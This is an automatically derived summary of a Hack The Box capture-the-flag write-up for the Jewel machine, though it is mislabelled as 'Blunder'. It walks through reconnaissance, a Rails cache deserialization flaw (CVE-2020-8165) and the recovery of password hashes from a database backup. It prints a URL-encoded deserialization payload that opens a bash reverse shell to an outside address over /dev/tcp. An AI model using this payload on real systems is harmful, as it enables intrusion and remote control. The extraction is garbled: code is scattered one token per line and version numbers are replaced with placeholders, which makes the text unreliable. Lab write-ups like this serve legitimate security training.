# Blunder - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6059134D9C392324`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Jewel/jewel-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Jewel/jewel-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Blunder - Write-up.

## Concept

Reproduce the documented solution for Blunder - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Blunder - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port and service scan with nmap:
- the blog and download a snapshot of it.
- alization that can lead to RCE:
- 2021-02-22

## Tools

nmap, burpsuite, curl, python, file, john, git, dig

## Phases

### recon: Port and service scan with nmap:

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.030s latency).
Not shown: 65532 filtered ports
PORT
STATE SERVICE VERSION
22/tcp
open ssh
OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|
2048 fd:80:8b:0c:73:93:d6:30:dc:ec:83:55:7c:9f:5d:12 (RSA)
|
256 61:99:05:76:54:07:92:ef:ee:34:cf:b7:3e:8a:05:c6 (ECDSA)
|_ 256 7c:6d:39:ca:e7:e8:9c:53:65:f7:e2:7e:c7:17:2d:c3 (ED25519)
8000/tcp open http
Apache httpd 2.4.38
|_http-generator: gitweb/2.20.1 git/2.20.1
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
| http-open-proxy: Potentially OPEN proxy.
|_Methods supported:CONNECTION
|_http-server-header: Apache/2.4.38 (Debian)
| http-title: {target_ip} Git
|_Requested resource was http://{target_ip}:8000/gitweb/
8080/tcp open http
nginx 1.14.2 (Phusion Passenger 6.0.6)
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.14.2 + Phusion Passenger 6.0.6
|_http-title: BL0G!
Service Info: Host: jewel.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Expected:** # Nmap 7.91 scan initiated Wed Feb 17 19:56:48 2021 as: nmap -sSVC -p- -v -oA nmap_scan
{target_ip}

### analysis: the blog and download a snapshot of it.

→ ,

**Expected:** $ curl --output blog.tar.gz -J -L
'http://{target_ip}:8000/gitweb/?p=.git;a=snapshot;h=5d6f436256c9575fbc7b1fb9621b18f0f8656741;sf=tgz'
...
$ tar xaf blog.tar.gz
$ cd .git-5d6f436

### exploitation: alization that can lead to RCE:

→ ,

**Expected:** Name: activesupport
Version: {target_ip}
Advisory: CVE-2020-8165
Criticality: Unknown
URL: https://groups.google.com/forum/#!topic/rubyonrails-security/bv6fW4S0Y1c
Title: Potentially unintended unmarshalling of user-provided objects in MemCacheStore and
RedisCacheStore
...
Solution: upgrade to ~> {target_ip}, >= {target_ip}

### analysis: 2021-02-22

→ , → ,

**Expected:** $ grep -rn 'raw: true' app
app/controllers/application_controller.rb:32:
@current_username =
cache.fetch("username_#{session[:user_id]}", raw: true) do
...
app/controllers/users_controller.rb:37:
@current_username =
cache.fetch("username_#{session[:user_id]}", raw: true) {user_params[:username]}
...
app/controllers/users_controller.rb

### analysis: L32-L49

, →

Documented artifact:
update
def
@user
User.find
(params
:id
)
=
[
]
@user
@user
current_user
if
&&
==
cache
ActiveSupport
Cache
RedisCacheStore.new
(
url:
"redis://127.0.0.1:6379/0"
)
=
::
::
cache
.delete
(
"username_
#{
session
:user_id
}
"
)
[
]
@current_username
cache
.fetch
(
"username_
#{
session
:user_id
}
"
,
raw:
true
)
=
[
]
user_params
:username
{
[
]}

**Expected:** @user
.update
(user_params)
if
flash
:success
"Your account was updated successfully"
[
] =
redirect_to articles_path
else
cache
.delete
(
"username_
#{
session
:user_id
}
"
)
[
]
render
'edit'
end
else
flash
:danger
"Not authorized"
[
] =
redirect_to articles_path
end
end

### analysis: Let’s see what is the format of an username to know if we can poison it.

→ , → , → , , → , →

**Expected:** $ grep -rn ':username' app
app/views/users/_form.html.erb:7:

app/views/users/_form.html.erb:8:

...
app/views/users/edit.html.erb:10:

app/views/users/edit.html.erb:11:

...
app/controllers/users_controller.rb:37:
@current_username =
cache.fetch("username_#{session[:user_id]}", raw: true) {user_params[:username]}
...
app/controllers/users_controller.rb:53:
params.require(:user).permit(:username, :email,
:password)
...
app/models/user.rb:6: validates :username, presence: true, uniqueness: { case_sensitive: false
}, length: { minimum: 3, maximum: 25 },

### analysis: L1-L11

, → , →

**Expected:** User
ActiveRecord
Base
class
<
::
has_many
:articles
has_secure_password
/\A[\w\d]+\z/
VALID_USER_REGEX
=
/\A[\w+\-.]+@[a-z\d\-.]+\.[a-z]+\z/i
VALID_EMAIL_REGEX
=
validates
:username
,
presence:
true
,
uniqueness:
case_sensitive:
false
,
length:
{
}
{
minimum:
3
,
maximum:
25
,
}
...
format
:
with:
{
VALID_USER_REGEX
}
validates
:email
,
presence:
true
,
length:
maximum:
105
,
uniqueness:
case_sensitive:
{
}
{
false
,
}
...
format
:
with:
{
VALID_EMAIL_REGEX
}
before_save
self
.email
email
.downcase
{
=
}
end

### analysis: Lets’ build the payload:

, → , →

**Expected:** $ bundle exec ruby exploit.rb
username=%04%08o%3A%40ActiveSupport%3A%3ADeprecation%3A%3ADeprecatedInstanceVariableProxy%09%3A%0E%40instanceo%3A%08ERB%07%3A%09%40srcI%22B%25x%28%2Fbin%2Fbash+-
c+%22bash+-
...
i+%26%3E%2Fdev%2Ftcp%2F10.10.14.125%2F9999+0%3E%261%22%29%0A%06%3A%06ET%3A%0C%40linenoi%00%3A%0C%40method%3A%0Bresult%3A%09%40varI%22%0C%40result%06%3B%09T%3A%10%40deprecatorIu%3A%1FActiveSupport%3A%3ADeprecation%00%06%3B%09T

### recon: Let’s find backup or config files in hope to discover passwords:

→ ,

**Expected:** bill@jewel:~$ find / -name *.sql -type f 2>/dev/null
/var/backups/dump_2020-08-27.sql
/usr/share/postgresql/11/extension/citext--1.4--1.5.sql
...
...
bill@jewel:~$ grep -n password /var/backups/dump_2020-08-27.sql
132:
password_digest character varying
229:COPY public.users (id, username, email, created_at, updated_at, password_digest) FROM
stdin;

### analysis: Let’s dig around line 229:

, → , →

**Expected:** --
-- Data for Name: users; Type: TABLE DATA; Schema: public; Owner: rails_dev
--
...
.users (
, username, email, created_at, updated_at, password_digest)
stdin;
COPY public
id
FROM
2
jennifer
jennifer@mail.htb
2020
-
08
-
27 05
:44:28
.551735
2020
-
08
-
27
05
:44:28
.551735
$2a$
12
$sZac9R2VSQYjOcBTTUYy6.Zd
.5
I02OnmkKnD3zA6MqMrzLKz0jeDO
...
1
bill
bill@mail.htb
2020
-
08
-
26 10
:24:03
.878232
2020
-
08
-
27 09
:18:11
.636483
$2a$
12
$QqfetsTSBVxMXpnTR.JfUeJXcJRHv5D5HImL0EHI7OzVomCrqlRxW
...
\.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Jewel/jewel-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Jewel/jewel-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
